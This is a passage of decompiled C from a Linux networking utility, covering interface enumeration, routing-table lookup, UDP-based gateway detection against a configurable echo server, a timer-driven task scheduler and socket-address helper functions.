            local_50 = local_c[7];
            ioctl(param_1,0x8913,&local_6c);
            local_1c = (uint)(short)local_5c;
          } while (((local_1c & 1) == 0) || (((local_1c & 8) != 0 && ((param_2 & 2) == 0))));
          local_30 = calloc(1,0x30);
          if (local_30 == (uint *)0x0) break;
          *local_2c = (uint)local_30;
          local_2c = local_30 + 0xb;
          *(short *)((int)local_30 + 0x1a) = (short)local_1c;
          *local_30 = *local_c;
          local_30[1] = local_c[1];
          local_30[2] = local_c[2];
          local_30[3] = local_c[3];
          *(undefined1 *)((int)local_30 + 0xf) = 0;
          if (((short)local_c[4] == 2) && (local_8 = local_c + 4, local_30[7] == 0)) {
            pvVar4 = calloc(1,0x10);
            local_30[7] = (uint)pvVar4;
            *(undefined2 *)((int)local_8 + 2) = local_ec[0].sa_data._0_2_;
            puVar3 = (uint *)local_30[7];
            *puVar3 = *local_8;
            puVar3[1] = local_8[1];
            puVar3[2] = local_8[2];
            puVar3[3] = local_8[3];
            if (((local_1c & 2) != 0) && ((param_2 & 4) != 0)) {
              ioctl(param_1,0x8919,&local_6c);
              local_8 = &local_5c;
              pvVar4 = calloc(1,0x10);
              local_30[9] = (uint)pvVar4;
              puVar3 = (uint *)local_30[9];
              *puVar3 = *local_8;
              puVar3[1] = local_8[1];
              puVar3[2] = local_8[2];
              puVar3[3] = local_8[3];
            }
            if (((local_1c & 0x10) != 0) && ((param_2 & 8) != 0)) {
              ioctl(param_1,0x8917,&local_6c);
              local_8 = &local_5c;
              pvVar4 = calloc(1,0x10);
              local_30[10] = (uint)pvVar4;
              puVar3 = (uint *)local_30[10];
              *puVar3 = *local_8;
              puVar3[1] = local_8[1];
              puVar3[2] = local_8[2];
              puVar3[3] = local_8[3];
            }
            if ((param_2 & 0x10) != 0) {
              ioctl(param_1,0x891b,&local_6c);
              local_8 = &local_5c;
              pvVar4 = calloc(1,0x10);
              local_30[8] = (uint)pvVar4;
              puVar3 = (uint *)local_30[8];
              *puVar3 = *local_8;
              puVar3[1] = local_8[1];
              puVar3[2] = local_8[2];
              puVar3[3] = local_8[3];
            }
          }
        }
        return local_34;
      }
      local_20 = local_4c;
    }
    local_24 = local_24 + 0x140;
    free(local_14);
  } while( true );
}



/* FUNCTION free_ifi_info @ 080584f7 */

void free_ifi_info(void *param_1)

{
  void *pvVar1;
  void *local_c;
  
  local_c = param_1;
  while (local_c != (void *)0x0) {
    if (*(int *)((int)local_c + 0x1c) != 0) {
      free(*(void **)((int)local_c + 0x1c));
    }
    if (*(int *)((int)local_c + 0x24) != 0) {
      free(*(void **)((int)local_c + 0x24));
    }
    if (*(int *)((int)local_c + 0x28) != 0) {
      free(*(void **)((int)local_c + 0x28));
    }
    if (*(int *)((int)local_c + 0x20) != 0) {
      free(*(void **)((int)local_c + 0x20));
    }
    pvVar1 = *(void **)((int)local_c + 0x2c);
    free(local_c);
    local_c = pvVar1;
  }
  return;
}



/* FUNCTION is_lan_addr @ 08058587 */

undefined4 is_lan_addr(short param_1)

{
  undefined4 local_8;
  
  if (((char)param_1 == '\n') || ((char)param_1 == '\x7f')) {
    local_8 = 1;
  }
  else if (param_1 == -0x5740) {
    local_8 = 1;
  }
  else {
    local_8 = 0;
  }
  return local_8;
}



/* FUNCTION ifi_dest_match @ 080585c8 */

int ifi_dest_match(int param_1,short *param_2)

{
  short sVar1;
  undefined2 uVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  undefined4 uVar6;
  int iVar7;
  int local_30;
  int local_20;
  uint local_14;
  int local_10;
  
  local_20 = 0;
  if (**(short **)(param_1 + 0x1c) == *param_2) {
    if (*param_2 == 2) {
      uVar3 = *(uint *)(*(int *)(param_1 + 0x1c) + 4);
      uVar4 = *(uint *)(*(int *)(param_1 + 0x20) + 4);
      uVar5 = *(uint *)(param_2 + 2);
      if ((uVar3 & uVar4) == (uVar4 & uVar5)) {
        local_20 = 5;
      }
      else {
        local_14 = 0xff;
        for (local_10 = 0; local_10 < 3; local_10 = local_10 + 1) {
          if ((uVar3 & local_14) == (local_14 & uVar5)) {
            local_20 = local_20 + 1;
          }
          local_14 = CONCAT31((int3)local_14,0xff);
        }
        iVar7 = is_lan_addr(uVar3);
        if ((iVar7 == 0) && (iVar7 = is_lan_addr(uVar5), iVar7 == 0)) {
          local_20 = local_20 + 2;
        }
      }
    }
    local_30 = local_20;
  }
  else {
    sVar1 = *param_2;
    uVar2 = **(undefined2 **)(param_1 + 0x1c);
    uVar6 = sock_ntop_host(*(undefined4 *)(param_1 + 0x1c),0x10);
    dlog(0,"ifi_dest_match","net.c",0x2ef,"matching interface: %s(%d) not the same family(%d)\n",
         uVar6,uVar2,sVar1);
    local_30 = -1;
  }
  return local_30;
}



/* FUNCTION findsaddr @ 08058716 */

undefined1 * findsaddr(int param_1)

{
  char *pcVar1;
  int iVar2;
  byte *pbVar3;
  byte *pbVar4;
  bool bVar5;
  bool bVar6;
  undefined1 *local_230;
  char local_22c [256];
  byte local_12c [256];
  uint local_2c;
  uint local_28;
  uint local_24;
  int local_20;
  int local_1c;
  FILE *local_18;
  uint local_14;
  uint local_10;
  
  local_10 = 0xffffffff;
  local_18 = fopen(route,"r");
  if (local_18 == (FILE *)0x0) {
    dlog(0,"findsaddr","net.c",799,"open %s: %m\n",route);
    local_230 = (undefined1 *)0x0;
  }
  else {
    local_1c = 0;
    local_14 = 0;
    device_4852 = '\0';
LAB_080588bd:
    pcVar1 = fgets((char *)local_12c,0x100,local_18);
    if (pcVar1 != (char *)0x0) {
      local_1c = local_1c + 1;
      if (local_1c == 1) goto code_r0x080587ae;
      goto LAB_080587fa;
    }
    fclose(local_18);
    if (device_4852 == '\0') {
      dlog(0,"findsaddr","net.c",0x33a,"no matching route!");
      local_230 = (undefined1 *)0x0;
    }
    else {
      local_230 = &device_4852;
    }
  }
  return local_230;
code_r0x080587ae:
  iVar2 = 5;
  bVar6 = true;
  bVar5 = false;
  pbVar3 = local_12c;
  pbVar4 = (byte *)"Iface";
  do {
    if (iVar2 == 0) break;
    iVar2 = iVar2 + -1;
    bVar5 = *pbVar3 < *pbVar4;
    bVar6 = *pbVar3 == *pbVar4;
    pbVar3 = pbVar3 + 1;
    pbVar4 = pbVar4 + 1;
  } while (bVar6);
  if ((!bVar5 && !bVar6) != bVar5) {
LAB_080587fa:
    local_20 = sscanf((char *)local_12c,"%s %x %x %*s %*s %*s %*s %x",local_22c,&local_24,&local_2c,
                      &local_28);
    if (local_20 != 4) {
      dlog(0,"findsaddr","net.c",0x32d,"junk in buffer");
      return (undefined1 *)0x0;
    }
    if (((*(uint *)(param_1 + 4) & local_28) == local_24) &&
       (((local_14 < local_28 || (local_14 == 0)) && (local_2c < local_10)))) {
      local_14 = local_28;
      strcpy(&device_4852,local_22c);
      local_10 = local_2c;
    }
  }
  goto LAB_080588bd;
}



/* FUNCTION ifi_select @ 0805894a */

char * ifi_select(undefined4 param_1,short *param_2)

{
  char *pcVar1;
  char *pcVar2;
  int iVar3;
  void *pvVar4;
  char *local_1c;
  char *local_14;
  char *local_c;
  
  local_14 = (char *)0x0;
  pcVar1 = (char *)get_ifi_info(param_1,0x12);
  if (pcVar1 == (char *)0x0) {
    local_1c = (char *)0x0;
  }
  else {
    if (*param_2 == 2) {
      pcVar2 = (char *)findsaddr(param_2);
      if (pcVar2 != (char *)0x0) {
        for (local_c = pcVar1; local_c != (char *)0x0; local_c = *(char **)(local_c + 0x2c)) {
          iVar3 = strcmp(local_c,pcVar2);
          if (iVar3 == 0) {
            local_14 = malloc(0x30);
            if (local_14 != (char *)0x0) {
              pcVar2 = local_14;
              for (iVar3 = 0xc; iVar3 != 0; iVar3 = iVar3 + -1) {
                pcVar2[0] = '\0';
                pcVar2[1] = '\0';
                pcVar2[2] = '\0';
                pcVar2[3] = '\0';
                pcVar2 = pcVar2 + 4;
              }
              strcpy(local_14,local_c);
              pvVar4 = malloc(0x10);
              *(void **)(local_14 + 0x1c) = pvVar4;
              sockcpy(*(undefined4 *)(local_14 + 0x1c),*(undefined4 *)(local_c + 0x1c));
            }
            break;
          }
        }
      }
    }
    free_ifi_info(pcVar1);
    local_1c = local_14;
  }
  return local_1c;
}



/* FUNCTION print_ifi_info @ 08058a61 */

void print_ifi_info(char *param_1)

{
  char *pcVar1;
  
  pcVar1 = param_1;
  printf("%s: < ",param_1);
  if ((*(ushort *)(param_1 + 0x1a) & 1) != 0) {
    printf("UP ",pcVar1);
  }
  if ((*(ushort *)(param_1 + 0x1a) & 2) != 0) {
    printf("BCAST ",pcVar1);
  }
  if ((*(ushort *)(param_1 + 0x1a) & 0x1000) != 0) {
    printf("MCAST ",pcVar1);
  }
  if ((*(ushort *)(param_1 + 0x1a) & 8) != 0) {
    printf("LOOP ",pcVar1);
  }
  if ((*(ushort *)(param_1 + 0x1a) & 0x10) != 0) {
    printf("P2P ");
  }
  puts(">");
  if (*(int *)(param_1 + 0x1c) != 0) {
    pcVar1 = (char *)sock_ntop_host(*(int *)(param_1 + 0x1c),0x10);
    printf("\tIP addr: %s\n",pcVar1);
  }
  if (*(int *)(param_1 + 0x24) != 0) {
    pcVar1 = (char *)sock_ntop_host(*(int *)(param_1 + 0x24),0x10);
    printf("\tBroadcast addr: %s\n",pcVar1);
  }
  if (*(int *)(param_1 + 0x28) != 0) {
    pcVar1 = (char *)sock_ntop_host(*(int *)(param_1 + 0x28),0x10);
    printf("\tDestination addr: %s\n",pcVar1);
  }
  if (*(int *)(param_1 + 0x20) != 0) {
    pcVar1 = (char *)sock_ntop_host(*(int *)(param_1 + 0x20),0x10);
    printf("\tSubnet mask: %s\n",pcVar1);
  }
  return;
}



/* FUNCTION echo_gateway_addr @ 08058bd9 */

undefined1 * echo_gateway_addr(undefined4 param_1,uint param_2)

{
  char cVar1;
  int iVar2;
  char *pcVar3;
  ssize_t sVar4;
  uint uVar5;
  byte *pbVar6;
  char *pcVar7;
  byte *pbVar8;
  bool bVar9;
  bool bVar10;
  undefined1 *local_94;
  socklen_t local_90;
  byte local_8c [16];
  undefined2 local_7c;
  pollfd local_78;
  timeval local_70;
  undefined4 local_68;
  char local_62 [30];
  sockaddr local_44;
  sockaddr local_34;
  int local_24;
  int local_20;
  char *local_1c;
  int local_18;
  int local_14;
  
  local_20 = 8;
  local_1c = (char *)0x0;
  local_18 = 0x3a;
  iVar2 = is_valid_addr(gwaddr_4971,0x10);
  if (iVar2 != 0) {
    gettimeofday(&local_70,(__timezone_ptr_t)0x0);
    if (local_70.tv_sec - last_4972 < 0x3d) {
      return gwaddr_4971;
    }
    gwaddr_4971._0_4_ = 0;
    gwaddr_4971._4_4_ = 0;
    gwaddr_4971._8_4_ = 0;
    gwaddr_4971._12_4_ = 0;
  }
  if (param_2 < 0x10) {
    logfail(0,"echo_gateway_addr","net.c",0x396);
    local_94 = (undefined1 *)0x0;
  }
  else {
    local_1c = getenv("ECHOSVR_ADDR");
    if (((local_1c == (char *)0x0) || (*local_1c == '\0')) &&
       ((local_1c = getenv("GKADDR"), local_1c == (char *)0x0 || (*local_1c == '\0')))) {
      local_1c = "202.96.136.145";
    }
    uVar5 = 0xffffffff;
    pcVar3 = local_1c;
    do {
      if (uVar5 == 0) break;
      uVar5 = uVar5 - 1;
      cVar1 = *pcVar3;
      pcVar3 = pcVar3 + 1;
    } while (cVar1 != '\0');
    pcVar3 = local_1c;
    pcVar7 = local_62;
    for (uVar5 = ~uVar5; uVar5 != 0; uVar5 = uVar5 - 1) {
      *pcVar7 = *pcVar3;
      pcVar3 = pcVar3 + 1;
      pcVar7 = pcVar7 + 1;
    }
    local_1c = local_62;
    pcVar3 = strchr(local_1c,local_18);
    if (pcVar3 == (char *)0x0) {
      uVar5 = 0xffffffff;
      pcVar3 = local_1c;
      do {
        if (uVar5 == 0) break;
        uVar5 = uVar5 - 1;
        cVar1 = *pcVar3;
        pcVar3 = pcVar3 + 1;
      } while (cVar1 != '\0');
      builtin_strncpy(local_1c + (~uVar5 - 1),":54210",7);
    }
    local_68 = 0x10;
    iVar2 = sock_aton(local_1c,&local_34,&local_68);
    if (iVar2 < 0) {
      dlog(0,"echo_gateway_addr","net.c",0x3af,"echo server address is not correct.");
      local_94 = (undefined1 *)0x0;
    }
    else {
      dlog(0,"echo_gateway_addr","net.c",0x3b3,"Echo addr: %s\n",local_1c);
      local_44.sa_family = 2;
      local_44.sa_data[2] = '\0';
      local_44.sa_data[3] = '\0';
      local_44.sa_data[4] = '\0';
      local_44.sa_data[5] = '\0';
      local_44.sa_data._0_2_ = htons(0);
      local_24 = udp_bind(0xffffffff,&local_44,0x10);
      if (local_24 < 0) {
        logsyserr(0,"echo_gateway_addr","net.c",0x3ba);
        local_94 = (undefined1 *)0x0;
      }
      else {
LAB_0805908f:
        do {
          do {
            local_20 = local_20 + -1;
            if (local_20 == -1) {
LAB_0805909d:
              close(local_24);
              return (undefined1 *)0x0;
            }
            uVar5 = 0xffffffff;
            pcVar3 = req_4970;
            do {
              if (uVar5 == 0) break;
              uVar5 = uVar5 - 1;
              cVar1 = *pcVar3;
              pcVar3 = pcVar3 + 1;
            } while (cVar1 != '\0');
            sVar4 = sendto(local_24,req_4970,~uVar5 - 1,0,&local_34,0x10);
            if (sVar4 < 0) {
              logsyserr(0,"echo_gateway_addr","net.c",0x3c3);
              goto LAB_0805909d;
            }
            local_78.fd = local_24;
            local_78.events = 1;
            local_14 = poll(&local_78,1,0xfa);
            if (local_14 < 0) {
              logsyserr(0,"echo_gateway_addr","net.c",0x3ca);
              goto LAB_0805909d;
            }
            if (local_14 < 1) {
              logfail(0,"echo_gateway_addr","net.c",0x3e3);
              goto LAB_0805908f;
            }
          } while ((local_78.revents & 1U) == 0);
          local_90 = 0x10;
          sVar4 = recvfrom(local_24,local_8c,0x14,0,&local_44,&local_90);
          bVar9 = false;
          bVar10 = sVar4 == 0;
          if (sVar4 < 0) {
            logsyserr(0,"echo_gateway_addr","net.c",0x3d4);
            goto LAB_0805909d;
          }
          iVar2 = 0xc;
          pbVar6 = local_8c;
          pbVar8 = (byte *)"ECHOGWADDRRP";
          do {
            if (iVar2 == 0) break;
            iVar2 = iVar2 + -1;
            bVar9 = *pbVar6 < *pbVar8;
            bVar10 = *pbVar6 == *pbVar8;
            pbVar6 = pbVar6 + 1;
            pbVar8 = pbVar8 + 1;
          } while (bVar10);
        } while ((!bVar9 && !bVar10) != bVar9);
        gwaddr_4971[4] = local_8c[0xc];
        gwaddr_4971[5] = local_8c[0xd];
        gwaddr_4971[6] = local_8c[0xe];
        gwaddr_4971[7] = local_8c[0xf];
        gwaddr_4971._2_2_ = local_7c;
        gwaddr_4971._0_2_ = 2;
        close(local_24);
        local_94 = gwaddr_4971;
      }
    }
  }
  return local_94;
}



/* FUNCTION trace_gateway_addr @ 080590c3 */

undefined1 * trace_gateway_addr(short *param_1)

{
  undefined4 uVar1;
  undefined1 *local_28;
  undefined4 local_24;
  undefined4 local_20;
  char *local_1c;
  char *local_18;
  int local_14;
  int local_10;
  long local_c;
  short *local_8;
  
  if (*param_1 == 2) {
    gst_gate_sockaddr_in_5062._0_4_ = 0;
    gst_gate_sockaddr_in_5062._4_4_ = 0;
    gst_gate_sockaddr_in_5062._8_4_ = 0;
    gst_gate_sockaddr_in_5062._12_4_ = 0;
    local_8 = param_1;
    local_20 = *(undefined4 *)(param_1 + 2);
    local_1c = getenv("GATE_METRIC");
    if (local_1c == (char *)0x0) {
      local_14 = 0;
    }
    else {
      local_14 = atoi(local_1c);
    }
    local_18 = getenv("GATE_TIMEOUT");
    if (local_18 == (char *)0x0) {
      local_c = 3000;
    }
    else {
      local_c = atol(local_18);
    }
    local_10 = get_gate_addr(local_20,local_14 + 1,local_c,&local_24);
    if (local_10 == 0) {
      gst_gate_sockaddr_in_5062._0_2_ = 2;
      gst_gate_sockaddr_in_5062._4_4_ = local_24;
      uVar1 = sock_ntop_host(gst_gate_sockaddr_in_5062,0x10);
      dlog(0,"trace_gateway_addr","net.c",0x428,&DAT_0805f847,uVar1);
      local_28 = gst_gate_sockaddr_in_5062;
    }
    else {
      dlog(0,"trace_gateway_addr","net.c",0x421,"failed: %d",local_10);
      local_28 = (undefined1 *)0x0;
    }
  }
  else {
    logfail(0,"trace_gateway_addr","net.c",0x405);
    local_28 = (undefined1 *)0x0;
  }
  return local_28;
}



/* FUNCTION detect_gateway_addr @ 0805925e */

int detect_gateway_addr(undefined4 param_1,undefined4 param_2)

{
  int local_8;
  
  local_8 = echo_gateway_addr(param_1,param_2);
  if ((local_8 == 0) && (local_8 = trace_gateway_addr(param_1,param_2), local_8 == 0)) {
    return 0;
  }
  return local_8;
}



/* FUNCTION getifaddr @ 080592ae */

undefined4 getifaddr(char *param_1,undefined4 param_2,int *param_3)

{
  undefined4 uVar1;
  undefined4 local_38;
  char local_2c [16];
  undefined1 auStack_1c [16];
  int local_c;
  int local_8;
  
  local_c = socket(0x11,2,0);
  if (local_c < 0) {
    logfail(0,"getifaddr","net.c",0x441);
    local_38 = 0xffffffff;
  }
  else {
    strncpy(local_2c,param_1,0x10);
    local_8 = ioctl(local_c,0x8915,local_2c);
    if (local_8 < 0) {
      dlog(0,"getifaddr","net.c",0x449,"Bad device name: %s (%m)",param_1);
      local_38 = 0;
    }
    else {
      uVar1 = socklen(auStack_1c);
      local_8 = sockncpy(param_2,*param_3,auStack_1c,uVar1);
      if (local_8 < 0) {
        logfail(0,"getifaddr","net.c",0x44e);
        local_38 = 0xffffffff;
      }
      else {
        *param_3 = local_8;
        local_38 = 0;
      }
    }
  }
  return local_38;
}



/* FUNCTION getsockifaddr @ 080593fe */

undefined4 getsockifaddr(int param_1,sa_family_t *param_2,int *param_3)

{
  int iVar1;
  undefined4 uVar2;
  sa_family_t *psVar3;
  undefined4 local_9c;
  socklen_t local_98;
  sockaddr local_94 [8];
  char *local_14;
  int local_10;
  int local_c;
  
  local_98 = 0x80;
  iVar1 = getsockname(param_1,local_94,&local_98);
  if (iVar1 < 0) {
    logfail(0,"getsockifaddr","net.c",0x45e);
    local_9c = 0xffffffff;
  }
  else if (local_94[0].sa_family == 2) {
    if (local_94[0].sa_data._2_4_ == 0) {
      local_14 = getenv("USE_INTERFACE");
      if (local_14 == (char *)0x0) {
        iVar1 = is_valid_addr(param_2,*param_3);
        if (iVar1 == 0) {
          psVar3 = param_2;
          for (iVar1 = *param_3; iVar1 != 0; iVar1 = iVar1 + -1) {
            *(undefined1 *)psVar3 = 0;
            psVar3 = (sa_family_t *)((int)psVar3 + 1);
          }
          *param_2 = local_94[0].sa_family;
        }
        local_c = ifi_select(param_1,param_2);
        if (local_c == 0) {
          logfail(0,"getsockifaddr","net.c",0x489);
          return 0xffffffff;
        }
        uVar2 = socklen(*(undefined4 *)(local_c + 0x1c));
        iVar1 = sockncpy(param_2,*param_3,*(undefined4 *)(local_c + 0x1c),uVar2);
        if (iVar1 < 0) {
          free_ifi_info(local_c);
          logfail(0,"getsockifaddr","net.c",0x48f);
          return 0xffffffff;
        }
        free_ifi_info(local_c);
      }
      else {
        iVar1 = getifaddr(local_14,param_2,param_3);
        if (iVar1 < 0) {
          logfail(0,"getsockifaddr","net.c",0x474);
          return 0xffffffff;
        }
        local_10 = getsockport(local_94);
        if (local_10 < 1) {
          uVar2 = socklen(local_94);
          uVar2 = sock_ntop_host(local_94,uVar2);
          dlog(0,"getsockifaddr","net.c",0x47d,"cannot get sockport: %s",uVar2);
        }
        else {
          dlog(0,"getsockifaddr","net.c",0x479,"port=%d",local_10);
          setsockport(param_2,local_10);
        }
      }
      local_9c = 0;
    }
    else {
      iVar1 = sockncpy(param_2,*param_3,local_94,0x10);
      if (iVar1 < 0) {
        logfail(0,"getsockifaddr","net.c",0x466);
        local_9c = 0xffffffff;
      }
      else {
        local_9c = 0;
      }
    }
  }
  else {
    local_9c = 0xffffffff;
  }
  return local_9c;
}



/* FUNCTION scheduler_init @ 08059744 */

void scheduler_init(undefined4 *param_1)

{
  *param_1 = 0;
  param_1[1] = 0;
  return;
}



/* FUNCTION scheduler_release @ 08059759 */

void scheduler_release(int *param_1)

{
  void *pvVar1;
  void *local_c;
  
  if (*param_1 != 0) {
    stop_timer(*param_1);
  }
  local_c = (void *)param_1[1];
  while (local_c != (void *)0x0) {
    pvVar1 = *(void **)((int)local_c + 0xc);
    free(local_c);
    local_c = pvVar1;
  }
  return;
}



/* FUNCTION scheduler_callback @ 080597a2 */

void scheduler_callback(int param_1)

{
  code *pcVar1;
  undefined4 uVar2;
  int iVar3;
  
  if (*(int *)(param_1 + 4) == 0) {
    scheduler_disable(param_1);
  }
  else {
    iVar3 = *(int *)(param_1 + 4);
    *(undefined4 *)(param_1 + 4) = *(undefined4 *)(iVar3 + 0xc);
    pcVar1 = *(code **)(iVar3 + 8);
    uVar2 = *(undefined4 *)(iVar3 + 4);
    iVar3 = log_function_enter(pcVar1);
    if (iVar3 != 0) {
      (*pcVar1)(uVar2);
    }
    log_function_exit(pcVar1);
    if (*(int *)(param_1 + 4) == 0) {
      scheduler_disable(param_1);
    }
  }
  return;
}



/* FUNCTION scheduler_enable @ 08059822 */

undefined4 scheduler_enable(int *param_1)

{
  int iVar1;
  undefined4 uVar2;
  
  if (*param_1 == 0) {
    iVar1 = _create_timer(0,param_1,scheduler_callback,"scheduler_callback");
    *param_1 = iVar1;
    if (*param_1 == 0) {
      return 0xffffffff;
    }
  }
  uVar2 = start_timer(*param_1,0xffffffff);
  return uVar2;
}



/* FUNCTION scheduler_disable @ 0805988a */

undefined4 scheduler_disable(int *param_1)

{
  if (*param_1 != 0) {
    stop_timer(*param_1);
  }
  return 0;
}



/* FUNCTION scheduler_add_task @ 080598ad */

undefined4 scheduler_add_task(int param_1,int param_2,int param_3,int param_4)

{
  int *__s;
  undefined4 local_18;
  int *local_8;
  
  scheduler_delete_task(param_1,param_2,param_3);
  __s = malloc(0x60);
  if (__s == (int *)0x0) {
    local_18 = 0xffffffff;
  }
  else {
    memset(__s,0,0x60);
    __s[1] = param_2;
    __s[2] = param_3;
    *__s = param_4;
    memset(__s + 4,0,0x50);
    btrace(__s + 4,0x14);
    local_8 = *(int **)(param_1 + 4);
    if ((local_8 == (int *)0x0) || (param_4 < *local_8)) {
      __s[3] = *(int *)(param_1 + 4);
      *(int **)(param_1 + 4) = __s;
      if (local_8 == (int *)0x0) {
        scheduler_enable(param_1);
      }
    }
    else {
      for (; local_8[3] != 0; local_8 = (int *)local_8[3]) {
        if (*(int *)local_8[3] < param_4) {
          __s[3] = local_8[3];
          local_8[3] = (int)__s;
          return 0;
        }
      }
      local_8[3] = (int)__s;
      __s[3] = 0;
    }
    local_18 = 0;
  }
  return local_18;
}



/* FUNCTION scheduler_delete_task @ 080599fa */

undefined4 scheduler_delete_task(int param_1,int param_2,int param_3)

{
  void *__ptr;
  undefined4 local_18;
  void *local_c;
  
  local_c = *(void **)(param_1 + 4);
  if (local_c == (void *)0x0) {
    local_18 = 0xffffffff;
  }
  else if ((*(int *)((int)local_c + 4) == param_2) && (*(int *)((int)local_c + 8) == param_3)) {
    *(undefined4 *)(param_1 + 4) = *(undefined4 *)((int)local_c + 0xc);
    free(local_c);
    local_18 = 0;
  }
  else {
    for (; *(int *)((int)local_c + 0xc) != 0; local_c = *(void **)((int)local_c + 0xc)) {
      if ((*(int *)(*(int *)((int)local_c + 0xc) + 4) == param_2) &&
         (*(int *)(*(int *)((int)local_c + 0xc) + 8) == param_3)) {
        __ptr = *(void **)((int)local_c + 0xc);
        *(undefined4 *)((int)local_c + 0xc) = *(undefined4 *)((int)__ptr + 0xc);
        free(__ptr);
        return 0;
      }
    }
    local_18 = 0xffffffff;
  }
  return local_18;
}



/* FUNCTION scheduler_delete_all @ 08059ab5 */

void scheduler_delete_all(int param_1,int param_2)

{
  void *pvVar1;
  int local_c;
  
  while ((*(int *)(param_1 + 4) != 0 && (*(int *)(*(int *)(param_1 + 4) + 4) == param_2))) {
    pvVar1 = *(void **)(param_1 + 4);
    *(undefined4 *)(param_1 + 4) = *(undefined4 *)((int)pvVar1 + 0xc);
    free(pvVar1);
  }
  local_c = *(int *)(param_1 + 4);
  if (local_c != 0) {
    while (*(int *)(local_c + 0xc) != 0) {
      if (*(int *)(*(int *)(local_c + 0xc) + 4) == param_2) {
        pvVar1 = *(void **)(local_c + 0xc);
        *(undefined4 *)(local_c + 0xc) = *(undefined4 *)((int)pvVar1 + 0xc);
        free(pvVar1);
      }
      else {
        local_c = *(int *)(local_c + 0xc);
      }
    }
  }
  return;
}



/* FUNCTION schedule_task @ 08059b4b */

void schedule_task(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  scheduler_add_task(&__app_thread_scheduler,param_1,param_2,param_3);
  return;
}



/* FUNCTION cancel_task @ 08059b74 */

void cancel_task(undefined4 param_1,undefined4 param_2)

{
  scheduler_delete_task(&__app_thread_scheduler,param_1,param_2);
  return;
}



/* FUNCTION cancel_all_task @ 08059b96 */

void cancel_all_task(undefined4 param_1)

{
  scheduler_delete_all(&__app_thread_scheduler,param_1);
  return;
}



/* FUNCTION socklen @ 08059bb4 */

undefined4 socklen(short *param_1)

{
  undefined4 local_8;
  
  if (*param_1 == 1) {
    local_8 = 0x6e;
  }
  else if (*param_1 == 2) {
    local_8 = 0x10;
  }
  else {
    local_8 = 0x10;
  }
  return local_8;
}



/* FUNCTION getsockport @ 08059bf2 */

uint getsockport(short *param_1)

{
  uint16_t uVar1;
  uint local_18;
  
  if (*param_1 == 2) {
    uVar1 = ntohs(param_1[1]);
    local_18 = (uint)uVar1;
  }
  else {
    local_18 = 0xffffffff;
  }
  return local_18;
}



/* FUNCTION setsockport @ 08059c3a */

undefined4 setsockport(short *param_1,undefined4 param_2)

{
  uint16_t uVar1;
  undefined4 local_18;
  
  if (*param_1 == 2) {
    uVar1 = htons((uint16_t)param_2);
    param_1[1] = uVar1;
    local_18 = param_2;
  }
  else {
    local_18 = 0xffffffff;
  }
  return local_18;
}



/* FUNCTION sockcmp @ 08059c81 */

int sockcmp(byte *param_1,byte *param_2)

{
  int iVar1;
  bool bVar2;
  bool bVar3;
  int local_10;
  
  if (*(short *)param_1 == *(short *)param_2) {
    iVar1 = socklen(param_1);
    bVar2 = false;
    bVar3 = true;
    do {
      if (iVar1 == 0) break;
      iVar1 = iVar1 + -1;
      bVar2 = *param_1 < *param_2;
      bVar3 = *param_1 == *param_2;
      param_1 = param_1 + 1;
      param_2 = param_2 + 1;
    } while (bVar3);
    local_10 = (int)(char)((!bVar2 && !bVar3) - bVar2);
  }
  else {
    local_10 = -1;
  }
  return local_10;
}



/* FUNCTION sockcpy @ 08059cef */

int sockcpy(undefined1 *param_1,undefined1 *param_2)

{
  int iVar1;
  int local_20;
  
  iVar1 = is_valid_addr(param_2,0);
  if (iVar1 == 0) {
    local_20 = -1;
  }
  else {
    local_20 = socklen(param_2);
    for (iVar1 = local_20; iVar1 != 0; iVar1 = iVar1 + -1) {
      *param_1 = *param_2;
      param_2 = param_2 + 1;
      param_1 = param_1 + 1;
    }
  }
  return local_20;
}



/* FUNCTION sockncpy @ 08059d45 */

uint sockncpy(undefined1 *param_1,uint param_2,undefined1 *param_3,undefined4 param_4)

{
  int iVar1;
  uint uVar2;
  uint local_10;
  
  iVar1 = is_valid_addr(param_3,param_4);
  if (iVar1 == 0) {
    local_10 = 0xffffffff;
  }
  else {
    local_10 = socklen(param_3);
    if (param_2 < local_10) {
      local_10 = 0xffffffff;
    }
    else {
      for (uVar2 = local_10; uVar2 != 0; uVar2 = uVar2 - 1) {
        *param_1 = *param_3;
        param_3 = param_3 + 1;
        param_1 = param_1 + 1;
      }
    }
  }
  return local_10;
}



/* FUNCTION sock_ntop_host @ 08059dab */

undefined1 * sock_ntop_host(short *param_1)

{
  uint16_t uVar1;
  char *pcVar2;
  undefined1 *local_18;
  char local_f [7];
  short *local_8;
  
  if (*param_1 == 2) {
    local_8 = param_1;
    pcVar2 = inet_ntop(2,param_1 + 2,str_3114,0x80);
    if (pcVar2 == (char *)0x0) {
      local_18 = (undefined1 *)0x0;
    }
    else {
      uVar1 = ntohs(local_8[1]);
      if (uVar1 != 0) {
        uVar1 = ntohs(local_8[1]);
        snprintf(local_f,7,":%d",(uint)uVar1);
        strcat(str_3114,local_f);
      }
      local_18 = str_3114;
    }
  }
  else {
    local_18 = (undefined1 *)0x0;
  }
  return local_18;
}



/* FUNCTION parse_ipv4_addr @ 08059e70 */

undefined4 parse_ipv4_addr(char *param_1,undefined2 *param_2)

{
  uint16_t uVar1;
  ushort **ppuVar2;
  int *piVar3;
  undefined4 local_18;
  char *local_14;
  uint16_t local_e;
  int local_c;
  int local_8;
  
  local_e = 0;
  ppuVar2 = __ctype_b_loc();
  if (((*ppuVar2)[*param_1] & 0x2000) != 0) {
    param_1 = param_1 + 1;
  }
  for (local_8 = 0; local_8 < 4; local_8 = local_8 + 1) {
    local_c = strtol(param_1,&local_14,10);
    if ((param_1 == local_14) || (piVar3 = __errno_location(), *piVar3 == 0x22)) {
      return 0xffffffff;
    }
    if ((((local_8 < 3) && (*local_14 != '.')) || (local_c < 0)) || (0xff < local_c)) {
      return 0xffffffff;
    }
    param_1 = local_14 + 1;
    *(char *)((int)&local_18 + local_8) = (char)local_c;
  }
  if (*local_14 == ':') {
    local_c = strtol(param_1,&local_14,10);
    if ((param_1 == local_14) || (piVar3 = __errno_location(), *piVar3 == 0x22)) {
      return 0xffffffff;
    }
    if ((local_c < 0) || (0xffff < local_c)) {
      return 0xffffffff;
    }
    local_e = (uint16_t)local_c;
  }
  *param_2 = 2;
  *(undefined4 *)(param_2 + 2) = local_18;
  uVar1 = htons(local_e);
  param_2[1] = uVar1;
  return 0;
}



/* FUNCTION sock_aton @ 08059fcf */

undefined4 sock_aton(undefined4 param_1,undefined4 *param_2,uint *param_3)

{
